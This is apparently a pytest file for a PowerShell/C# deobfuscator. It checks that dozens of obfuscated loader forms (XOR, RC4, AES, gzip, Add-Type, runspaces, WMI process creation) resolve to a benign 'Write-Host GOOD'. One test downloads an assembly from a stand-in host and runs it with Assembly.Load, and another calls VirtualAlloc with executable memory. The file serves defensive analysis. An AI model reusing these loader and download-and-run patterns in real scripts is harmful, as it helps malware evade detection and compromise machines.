"""PowerShell 5-7 as loaders write it today, and the C# they compile with Add-Type: followed to what they run.

Every script below hides the same harmless line, ``Write-Host 'GOOD'`` (or a command that echoes it)."""

from __future__ import annotations

import time

import pytest

from docutracex.resolve import ps_eval

USINGS = (
    "using System;using System.IO;using System.Text;using System.Linq;using System.Collections.Generic;"
    "using System.Security.Cryptography;using System.IO.Compression;using System.Reflection;using System.Net;"
    "using System.Diagnostics;using System.Runtime.InteropServices;")
SCRIPTS = {
    'class static': (
        'class A{static [string] D([int[]]$a){return -join($a|%{[char]($_ -bxor 1)})}};iex ([A]::D(@(86,115,104,117,100'
        ',44,73,110,114,117,33,38,70,78,78,69,38)))'
    ),
    'class inst': (
        "class A{[int]$k; A([int]$k){$this.k=$k} [string] D([int[]]$a){$o='';foreach($b in $a){$o+=[char]($b -bxor $thi"
        's.k)};return $o}};$x=[A]::new(1);iex $x.D(@(86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,69,38))'
    ),
    'class inherit': (
        "class A{[int]$k; A([int]$k){$this.k=$k} [string] D([int[]]$a){$o='';foreach($b in $a){$o+=[char]($b -bxor $thi"
        's.k)};return $o}} class B:A{B():base(1){}};iex ([B]::new().D(@(86,115,104,117,100,44,73,110,114,117,33,38,70,7'
        '8,78,69,38)))'
    ),
    'class static prop': (
        'class A{static [int]$k=1; static [string] D([int[]]$a){return -join($a|%{[char]($_ -bxor [A]::k)})}};iex ([A]:'
        ':D(@(86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,69,38)))'
    ),
    'enum': (
        'enum K{Uno=1;Dos=2};iex (-join(@(86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,69,38)|%{[char]($_ -bxor '
        '[int][K]::Uno)}))'
    ),
    'ternary': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};$c=$true ? (d 86,115,104,117,100,44,73,110,114,117,33,38,70,78'
        ",78,69,38) : 'no';iex $c"
    ),
    '??': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};$c=$null ?? (d 86,115,104,117,100,44,73,110,114,117,33,38,70,7'
        '8,78,69,38);iex $c'
    ),
    '??=': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};$c=$null;$c??=(d 86,115,104,117,100,44,73,110,114,117,33,38,70'
        ',78,78,69,38);iex $c'
    ),
    '?.': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};$o=[pscustomobject]@{v=(d 86,115,104,117,100,44,73,110,114,117'
        ',33,38,70,78,78,69,38)};iex ${o}?.v'
    ),
    'switch -regex matches': (
        "switch -regex ('k=1;86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,69,38'){'k=(\\d);(.*)'{$k=[int]$matches"
        "[1];iex (-join($matches[2].Split(',')|%{[char]([int]$_ -bxor $k)}))}}"
    ),
    'switch -wildcard': (
        "function d($a){-join($a|%{[char]($_ -bxor 1)})};switch -wildcard ('abc'){'a*'{iex (d 86,115,104,117,100,44,73,"
        '110,114,117,33,38,70,78,78,69,38)}}'
    ),
    'splat hash': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};$p=@{a=@(86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,6'
        '9,38)};iex (d @p)'
    ),
    'splat array': (
        'function e($x,$y){-join($x|%{[char]($_ -bxor $y)})};$p=@(@(86,115,104,117,100,44,73,110,114,117,33,38,70,78,78'
        ',69,38),1);iex (e @p)'
    ),
    'splat Start-Process': (
        "$p=@{FilePath='cmd.exe';ArgumentList='/c echo GOOD';WindowStyle='Hidden'};Start-Process @p"
    ),
    'ps create chain': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};[powershell]::Create().AddScript((d 86,115,104,117,100,44,73,1'
        '10,114,117,33,38,70,78,78,69,38)).Invoke()'
    ),
    'ps begininvoke': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};$r=[runspacefactory]::CreateRunspace();$r.Open();$p=[powershel'
        'l]::Create();$p.Runspace=$r;$p.AddScript((d 86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,69,38)).BeginI'
        'nvoke()'
    ),
    'ps AddCommand': (
        "function d($a){-join($a|%{[char]($_ -bxor 1)})};[powershell]::Create().AddCommand('iex').AddArgument((d 86,115"
        ',104,117,100,44,73,110,114,117,33,38,70,78,78,69,38)).Invoke()'
    ),
    'runspacepool': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};$rp=[runspacefactory]::CreateRunspacePool(1,2);$rp.Open();$p=['
        'PowerShell]::Create().AddScript({param($x) iex $x}).AddArgument((d 86,115,104,117,100,44,73,110,114,117,33,38,'
        '70,78,78,69,38));$p.RunspacePool=$rp;$p.BeginInvoke()'
    ),
    'foreach -parallel': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};@((d 86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,69,38'
        '))|ForEach-Object -Parallel {iex $_}'
    ),
    'pipeline fn': (
        "function p{begin{$o=''}process{$o+=[char]($_ -bxor 1)}end{$o}};iex (86,115,104,117,100,44,73,110,114,117,33,38"
        ',70,78,78,69,38|p)'
    ),
    'filter': (
        'filter f{[char]($_ -bxor 1)};iex (-join(86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,69,38|f))'
    ),
    'param valuefrompipe': (
        'function p{param([Parameter(ValueFromPipeline)]$b)process{[char]($b -bxor 1)}};iex (-join(86,115,104,117,100,4'
        '4,73,110,114,117,33,38,70,78,78,69,38|p))'
    ),
    'trap': (
        'function d($a){-join($a|%{[char]($_ -bxor 1)})};trap{iex (d 86,115,104,117,100,44,73,110,114,117,33,38,70,78,7'
        "8,69,38);continue};throw 'x'"
    ),
    'catch typed': (
        "function d($a){-join($a|%{[char]($_ -bxor 1)})};try{throw [System.IO.IOException]::new('x')}catch [System.IO.I"
        'OException]{iex (d 86,115,104,117,100,44,73,110,114,117,33,38,70,78,78,69,38)}'
    ),
    'ps using ns': (
        'using namespace System.IO\nusing namespace System.IO.Compression\n$m=[MemoryStream]::new([Convert]::FromBase64St'
        "ring('H4sIAFufNWsC/wsvyixJ1fXILy5RUHf393dRBwAWyFuyEQAAAA=='));iex ([StreamReader]::new([GZipStream]::new($m,[C"
        'ompressionMode]::Decompress)).ReadToEnd())'
    ),
    'ps exception msg': (
        'try{throw "Write-Host \'GOOD\'"}catch{iex $_.Exception.Message}'
    ),
    'ps catch untyped': (
        'try{[int]\'zz\'}catch [System.FormatException]{iex "Write-Host \'GOOD\'"}'
    ),
    'ps throw typed wrong': (
        'try{throw [System.IO.IOException]::new(\'x\')}catch [System.ArgumentException]{\'no\'}catch{iex "Write-Host \'GOOD\''
        '"}'
    ),
    'ps multi': (
        '$a,$b,$c=\'Write-Host\',\'\'\'GO\',\'OD\'\'\';iex "$a $b$c"'
    ),
    'ps label': (
        "$o='';:o foreach($i in 1..3){foreach($j in 1..3){if($i -eq 2){break o};if($j -gt 1){continue o};$o+='x'}};if($"
        'o -eq \'x\'){iex "Write-Host \'GOOD\'"}'
    ),
    'ps wmiclass': (
        "([wmiclass]'Win32_Process').Create('cmd /c echo GOOD')"
    ),
    'ps wmimethod': (
        "Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd /c echo GOOD'"
    ),
    'ps cim splat': (
        "$a=@{ClassName='Win32_Process';MethodName='Create';Arguments=@{CommandLine='cmd /c echo GOOD'}};Invoke-CimMeth"
        'od @a'
    ),
    'ps job': (
        '$j=Start-Job -Name z {"Write-Host \'GOOD\'"};Wait-Job $j;iex (Receive-Job -Name z)'
    ),
    'ps stack': (
        '$s=[System.Collections.Generic.Stack[char]]::new();"Write-Host \'GOOD\'".ToCharArray()|%{$s.Push($_)};$o=\'\';whil'
        'e($s.Count){$o=[string]$s.Pop()+$o};iex $o'
    ),
    'ps list byte': (
        "$l=[Collections.Generic.List[byte]]::new();foreach($c in [Convert]::FromBase64String('V3JpdGUtSG9zdCAnR09PRCc="
        "')){$l.Add($c)};iex ([Text.Encoding]::UTF8.GetString($l.ToArray()))"
    ),
    'ps xml attr': (
        '$x=[xml]\'<r><i id="1" v="V3JpdGUtSG9zdCAnR09PRCc="/></r>\';iex ([Text.Encoding]::UTF8.GetString([Convert]::From'
        'Base64String($x.r.i.v)))'
    ),
    'ps int digits': (
        '$t=\'1\',\'2\';$k=[int]$t[0]+[int]\'2\';if($k -eq 3){iex "Write-Host \'GOOD\'"}'
    ),
    'ps try finally rethrow': (
        'try{try{throw \'a\'}finally{$z=1}}catch{iex "Write-Host \'GOOD\'"}'
    ),
    'ps params switch': (
        'function f([switch]$q,$v){if($q){iex $v}};f -q "Write-Host \'GOOD\'"'
    ),
    'ps begin end no pipe': (
        'function f{param($v)begin{$o=\'\'}process{$o+=$v}end{$o}};iex (f "Write-Host \'GOOD\'")'
    ),
    'ps enum flags': (
        'enum M{A=1;B=2};if([M]::B -eq 2 -and [M]2 -eq \'B\' -and "$([M]::A)" -eq \'A\'){iex "Write-Host \'GOOD\'"}'
    ),
    'ps hidden prop': (
        'class C{hidden [string]$z="Write-Host \'GOOD\'";[void] R(){iex $this.z}};[C]::new().R()'
    ),
    'ps class cast': (
        'class C{[string]$z};$c=[C]@{z="Write-Host \'GOOD\'"};iex $c.z'
    ),
    'ps class tostring': (
        'class C{[string] ToString(){return "Write-Host \'GOOD\'"}};iex "$([C]::new())"'
    ),
    'ps switch continue': (
        '$o=\'\';foreach($i in 1..3){switch($i){2{continue}};$o+=$i};if($o -eq \'123\'){iex "Write-Host \'GOOD\'"}'
    ),
}
CSHARP = {
    'rc4': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class R{public static byte[] D(byte[] key,byte[] data){byte[] s=ne"
        'w byte[256];for(int i=0;i<256;i++)s[i]=(byte)i;int j=0;for(int i=0;i<256;i++){j=(j+s[i]+key[i%key.Length])%256'
        ';byte t=s[i];s[i]=s[j];s[j]=t;}int a=0,b=0;byte[] o=new byte[data.Length];for(int n=0;n<data.Length;n++){a=(a+'
        "1)&255;b=(b+s[a])&255;byte t=s[a];s[a]=s[b];s[b]=t;o[n]=(byte)(data[n]^s[(s[a]+s[b])&255]);}return o;}}\n'@\niex"
        " ([Text.Encoding]::UTF8.GetString([R]::D([Text.Encoding]::ASCII.GetBytes('k3y'),[Convert]::FromBase64String('K"
        "eZsTYoTLIoxUVJnQ+IV7eM='))))"
    ),
    'aes': (
        'Add-Type -TypeDefinition @\'\n%USINGS%\nnamespace N{public static class C{static string P="pass";public static st'
        'ring D(string b){byte[] d=Convert.FromBase64String(b);using(Rfc2898DeriveBytes k=new Rfc2898DeriveBytes(P,Enco'
        'ding.ASCII.GetBytes("saltsalt"),1000)){using(Aes a=Aes.Create()){a.Mode=CipherMode.CBC;a.Padding=PaddingMode.P'
        'KCS7;a.Key=k.GetBytes(32);a.IV=k.GetBytes(16);using(MemoryStream ms=new MemoryStream()){using(CryptoStream s=n'
        'ew CryptoStream(ms,a.CreateDecryptor(),CryptoStreamMode.Write)){s.Write(d,0,d.Length);s.FlushFinalBlock();}ret'
        "urn Encoding.UTF8.GetString(ms.ToArray());}}}}}}\n'@\niex ([N.C]::D('L0X8mf+Ft+S7ot9PmiJhmOj8W7O+nSLEOOjKEzc8M/w"
        "='))"
    ),
    'aes transformfinal': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class C{public static string D(string b,string k,string v){var d=C"
        'onvert.FromBase64String(b);var a=new AesManaged{Key=Convert.FromBase64String(k),IV=Convert.FromBase64String(v)'
        ',Mode=CipherMode.CBC};var t=a.CreateDecryptor();return Encoding.UTF8.GetString(t.TransformFinalBlock(d,0,d.Len'
        "gth));}}\n'@\niex ([C]::D('L0X8mf+Ft+S7ot9PmiJhmOj8W7O+nSLEOOjKEzc8M/w=','ZDiEHZayedbQUD5AKFPTnINFIoCDVz6Ks9xFwY"
        "V3ra8=','oNEPvuT5ogff+qb/CYjOjA=='))"
    ),
    'gzip read loop': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class Z{public static string U(byte[] d){MemoryStream o=new Memory"
        'Stream();GZipStream g=new GZipStream(new MemoryStream(d),CompressionMode.Decompress);byte[] buf=new byte[1024]'
        ';int n;while((n=g.Read(buf,0,buf.Length))>0){o.Write(buf,0,n);}return Encoding.UTF8.GetString(o.ToArray());}}\n'
        "'@\niex ([Z]::U([Convert]::FromBase64String('H4sIAFufNWsC/wsvyixJ1fXILy5RUHf393dRBwAWyFuyEQAAAA==')))"
    ),
    'linq': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class L{public static string D(byte[] d){return new string(d.Selec"
        "t(c=>(char)(c^7)).ToArray());}}\n'@\niex ([L]::D([Convert]::FromBase64String('UHVuc2IqT2h0cycgQEhIQyA=')))"
    ),
    'uint hash key': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class H{static uint Hash(string s){uint h=5381;foreach(char c in s"
        ')h=h*33+c;return h;}public static string D(byte[] d){byte k=(byte)(Hash("seed")&0xFF);for(int i=0;i<d.Length;i'
        "++)d[i]^=k;return Encoding.ASCII.GetString(d);}}\n'@\niex ([H]::D([Convert]::FromBase64String('cVRPUkMLbklVUgYBY"
        "WlpYgE=')))"
    ),
    'lcg uint': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class H{public static string D(byte[] d,uint s){for(int i=0;i<d.Le"
        'ngth;i++){s=unchecked(s*1103515245+12345);d[i]=(byte)(d[i]^((s>>16)&0xff));}return Encoding.ASCII.GetString(d)'
        ";}}\n'@\niex ([H]::D([Convert]::FromBase64String('8ra8LUhI/7biFvw1WdgyWgY='),77))"
    ),
    'static ctor': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class T{static byte[] k;static T(){k=new byte[]{1,2,3};}public sta"
        'tic string D(byte[] d){var o=new List<byte>();int i=0;foreach(var c in d){o.Add((byte)(c^k[i++%k.Length]));}re'
        "turn Encoding.UTF8.GetString(o.ToArray());}}\n'@\niex ([T]::D([Convert]::FromBase64String('VnBqdWcuSW1wdSIkRk1MR"
        "SU=')))"
    ),
    'instance': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class I{private readonly int k;public int K{get{return k;}}public "
        'I(int k){this.k=k;}public string D(byte[] d){string r="";for(int i=0;i<d.Length;i++){r+=(char)(d[i]^K);}return'
        " r;}}\n'@\n$i=New-Object I 9;iex $i.D([Convert]::FromBase64String('XntgfWwkQWZ6fSkuTkZGTS4='))"
    ),
    'case names': (
        'Add-Type -TypeDefinition @\'\n%USINGS%\npublic class A{static string s="G";static string S="O";public static stri'
        'ng D(){string x="x",X="Write-Host \'";return X+s+S+S+"D\'";}}\n\'@\niex ([A]::D())'
    ),
    'array.reverse hex': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class A{public static string D(string h){byte[] b=new byte[h.Lengt"
        'h/2];for(int i=0;i<h.Length;i+=2)b[i/2]=Convert.ToByte(h.Substring(i,2),16);Array.Reverse(b);return Encoding.U'
        "TF8.GetString(b);}}\n'@\niex ([A]::D('27444f4f47272074736f482d6574697257'))"
    ),
    'switch': (
        'Add-Type -TypeDefinition @\'\n%USINGS%\npublic class A{static string P(int n){switch(n){case 0:case 1:return "GO"'
        ';case 2:{return "OD";}default:return "";}}public static string D(){string r="";for(int i=1;i<4;i++){if(i==3)co'
        'ntinue;r+=P(i);}return "Write-Host \'"+r+"\'";}}\n\'@\niex ([A]::D())'
    ),
    'do/ternary/tryparse': (
        'Add-Type -TypeDefinition @\'\n%USINGS%\npublic class A{public static string D(string c){var r="";var p=c.Split(\','
        "');int i=0;do{r+=i%2==0?(char)(int.Parse(p[i])-3):(char)(int.Parse(p[i])+3);i++;}while(i<p.Length);return r;}}"
        "\n'@\niex ([A]::D('90,111,108,113,104,42,75,108,118,113,35,36,74,76,82,65,42'))"
    ),
    'two classes': (
        "Add-Type -TypeDefinition @'\n%USINGS%\nclass K{public static byte[] G(){return new byte[]{5};}}public class A{pu"
        'blic static string D(byte[] d){byte[] k=K.G();byte[] o=new byte[d.Length];for(int i=0;i<d.Length;i++)o[i]=(byt'
        "e)(d[i]^k[0]);return Encoding.UTF8.GetString(o);}}\n'@\niex ([A]::D([Convert]::FromBase64String('UndscWAoTWp2cSU"
        "iQkpKQSI=')))"
    ),
    'unsafe other method': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class A{unsafe static void Z(byte* p){goto x;x:;}public static str"
        'ing D(string s){return s.Replace("#","");}}\n\'@\niex ([A]::D("Wri#te-Ho#st \'GO#OD\'"))'
    ),
    'lambda func': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class A{public static string D(byte[] d){Func<byte,int,byte> f=(q,"
        'k)=>(byte)(q^k);string r="";foreach(byte c in d)r+=(char)f(c,4);return r;}}\n\'@\niex ([A]::D([Convert]::FromBase'
        "64String('U3ZtcGEpTGt3cCQjQ0tLQCM=')))"
    ),
    'interpolation': (
        'Add-Type -TypeDefinition @\'\n%USINGS%\npublic class A{public static string D(string a){return $"Write-Host \'{a.T'
        'oUpper()}\'";}}\n\'@\niex ([A]::D(\'good\'))'
    ),
    'dictionary': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class A{static Dictionary<char,char> m=new Dictionary<char,char>{{"
        '\'1\',\'G\'},{\'2\',\'O\'},{\'3\',\'D\'}};public static string D(string s){string r="";foreach(char c in s){r+=m.ContainsK'
        'ey(c)?m[c]:c;}return r;}}\n\'@\niex ([A]::D("Write-Host \'1223\'"))'
    ),
    'cs exception': (
        'Add-Type -TypeDefinition @\'\n%USINGS%\npublic class A{public static string D(){try{throw new Exception("GOOD");}'
        'catch(Exception e){return "Write-Host \'"+e.Message+"\'";}finally{}}}\n\'@\niex ([A]::D())'
    ),
    'nested types>>': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class A{public static string D(int[] d){List<List<int>> l=new List"
        '<List<int>>();l.Add(new List<int>(d));string r="";foreach(var a in l)foreach(var c in a)r+=(char)(c>>1);return'
        " r;}}\n'@\niex ([A]::D(@(174,228,210,232,202,90,144,222,230,232,64,78,142,158,158,136,78)))"
    ),
    'base ctor': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic class P{protected int k;public P(int k){this.k=k;}public virtual i"
        'nt Z(int c){return c;}}public class A:P{public A():base(6){}public override int Z(int c){return c^k;}public st'
        'ring D(byte[] d){string r="";foreach(byte c in d)r+=(char)Z(c);return r;}}\n\'@\niex (New-Object A).D([Convert]::'
        "FromBase64String('UXRvcmMrTml1ciYhQUlJQiE='))"
    ),
    'arrow method': (
        "Add-Type -TypeDefinition @'\n%USINGS%\npublic static class A{public static string D(string s)=>Encoding.UTF8.Get"
        "String(Convert.FromBase64String(s));}\n'@\niex ([A]::D('V3JpdGUtSG9zdCAnR09PRCc='))"
    ),
    'passthru': (
        "$t=Add-Type -Name Q -Namespace W -PassThru -MemberDefinition 'public static string D(string s){return System.T"
        "ext.Encoding.UTF8.GetString(System.Convert.FromBase64String(s));}';iex $t::D('V3JpdGUtSG9zdCAnR09PRCc=')"
    ),
}


def _seen(code: str) -> str:
    """What it ran, step by step (not the source it was hidden in)."""
    s = ps_eval.resolve(code)
    return "\n".join([str(x.data) for x in s.stages if "C# source" not in x.sink] + [str(x) for x in s.steps if "Add-Type" not in str(x)])


@pytest.mark.parametrize("name", SCRIPTS)
def test_modern_powershell(name: str) -> None:
    assert "GOOD" in _seen(SCRIPTS[name])


@pytest.mark.parametrize("name", CSHARP)
def test_csharp_of_add_type(name: str) -> None:
    assert "GOOD" in _seen(CSHARP[name].replace("%USINGS%", USINGS))


def _cs(body: str) -> ps_eval.Sinks:
    return ps_eval.resolve("Add-Type -TypeDefinition @'\n" + USINGS + "public class A{" + body + "}\n'@\n[A]::R()")


def test_csharp_downloads_starts_and_injects() -> None:
    s = _cs('public static void R(){byte[] d=new WebClient().DownloadData("https://billing-portal.example/a.bin");'
            "Assembly.Load(d).EntryPoint.Invoke(null,null);}")
    assert s.downloads[0]["url"] == "https://billing-portal.example/a.bin" and "Assembly.Load" in s.downloads[0]["use"]
    s = _cs('public static void R(){var p=new ProcessStartInfo();p.FileName="cmd.exe";p.Arguments="/c ver";Process.Start(p);}')
    assert any("Process.Start cmd.exe /c ver" in x["what"] for x in s.steps)
    s = _cs('[DllImport("kernel32.dll")]static extern IntPtr VirtualAlloc(IntPtr a,uint s,uint t,uint p);public static void R(){'
            "byte[] d=new byte[80];for(int i=0;i<d.Length;i++)d[i]=(byte)((i+3)^3);IntPtr m=VirtualAlloc(IntPtr.Zero,80,0x3000,0x40);"
            "if(m==IntPtr.Zero)return;Marshal.Copy(d,0,m,d.Length);}")
    assert any(bytes(x.data) == bytes((i + 3) ^ 3 for i in range(80)) for x in s.stages if "Marshal.Copy" in x.sink)
    assert any("Windows API VirtualAlloc(0, 80, 12288, 64)" in x["what"] for x in s.steps)


def _run(code: str) -> str:
    s = ps_eval.resolve(code)
    assert not s.errors, s.errors
    return str(s.stages[-1].data)


def test_key_then_iv_from_the_same_derivation() -> None:
    import hashlib
    whole = hashlib.pbkdf2_hmac("sha1", b"pass", b"saltsalt", 1000, 48)
    got = _run("$k=New-Object Security.Cryptography.Rfc2898DeriveBytes('pass',[Text.Encoding]::ASCII.GetBytes('saltsalt'),1000);"
               "$a=$k.GetBytes(32);$b=$k.GetBytes(16);iex ('w '+[BitConverter]::ToString($a+$b).Replace('-',''))")
    assert got == "w " + whole.hex().upper()


def test_password_derive_bytes_is_pbkdf1() -> None:
    it = ps_eval.Interp(ps_eval.Sinks("powershell"))
    o = ps_eval.Obj("pbkdf1", count=0, base=None, extra=None, alg="sha1")
    # the published PBKDF1 vector: SHA-1, 1000 rounds, 16 bytes
    assert it.derive_old(o, b"password", bytes.fromhex("78578e5a5d63cb06"), 1000, 16).hex() == "dc19847e05c64d2faf10ebfb4a3d2a20"


def test_process_start_is_followed() -> None:
    s = ps_eval.resolve("[Diagnostics.Process]::Start('cmd.exe','/c ver');$p=New-Object Diagnostics.Process;"
                        "$p.StartInfo.FileName='a.exe';$p.StartInfo.Arguments='-x';$p.Start()")
    assert not s.errors and [x["what"] for x in s.steps] == ["Process.Start cmd.exe /c ver", "Process.Start a.exe -x"]


def test_forms_that_lost_the_script_before() -> None:
    assert _run("if($a = 'w 1'){iex $a}") == "w 1"
    assert _run("iex (-join('1 w'[2..0].ForEach{$_}))") == "w 1"
    assert _run("function global:f($x){$x};iex (global:f 'w 1')") == "w 1"
    assert _run("$z = Write-Output 'w 1' 2>&1 | Out-String;iex $z 2>$null") == "w 1"
    assert _run("$h=@{a=if($true){'w 1'}else{'no'}};iex $h.a") == "w 1"
    assert _run("iex (('a1','w 1' -match '^w') -join '')") == "w 1"
    s = ps_eval.resolve("'Write-Host 1' > C:\\Users\\Public\\a.ps1")
    assert any(b"Write-Host 1" in (x.data if isinstance(x.data, bytes) else str(x.data).encode()) for x in s.stages)


HOSTILE = {
    "derivations": "for(int i=0;i<999;i++){new Rfc2898DeriveBytes(\"a\",new byte[8],999999).GetBytes(32);}",
    "arrays": "var l=new List<int[]>();for(int i=0;i<999999;i++)l.Add(new int[4000000]);",
    "text": "string s=\"aaaaaaaa\";for(int i=0;i<99;i++)s+=s;",
    "list": "var l=new List<int>(new int[]{1,2});for(int i=0;i<60;i++)l=l.Concat(l).ToList();",
    "recursion": "R();",
    "forever": "while(true){}",
}


@pytest.mark.parametrize("name", HOSTILE)
def test_csharp_made_to_exhaust_the_analysis(name: str) -> None:
    t = time.monotonic()
    _cs("public static void R(){" + HOSTILE[name] + "}")
    assert time.monotonic() - t < 30


def test_powershell_made_to_exhaust_the_analysis() -> None:
    t = time.monotonic()
    ps_eval.resolve("$l=[Collections.Generic.List[int]]::new();$l.Add(1);1..70|%{$l.AddRange($l)}")
    ps_eval.resolve("'{0,999999999}' -f 1;'{0:D999999999}' -f 1;(5).ToString('X999999999')")
    ps_eval.resolve("class A{[A]$b=[A]::new()};[A]::new();class B:B{};[B]::new()")
    s = ps_eval.resolve("1..9|%{(New-Object Security.Cryptography.Rfc2898DeriveBytes('a',[byte[]](1..8),999999)).GetBytes(32)};iex 'w'")
    assert not s.stages                                    # stopped: the cost is counted over the whole script
    ps_eval.resolve("[xml]'<!DOCTYPE a [<!ENTITY b \"x\">]><a>&b;</a>'")
    assert time.monotonic() - t < 30


def test_modern_loader_sample() -> None:
    import samplegen
    s = ps_eval.resolve(samplegen.load().ps_modern_loader_ps1().decode())
    assert not s.errors and not s.unresolved
    assert any(x.sink == "[powershell]::AddScript" and "etapa en memoria" in str(x.data) for x in s.stages)
    assert any(x.sink == "Assembly.Load" and bytes(x.data).startswith(b"MZ") for x in s.stages)
    assert s.downloads[0]["url"] == "https://billing-portal.example/inv/0187/etapa2.ps1"
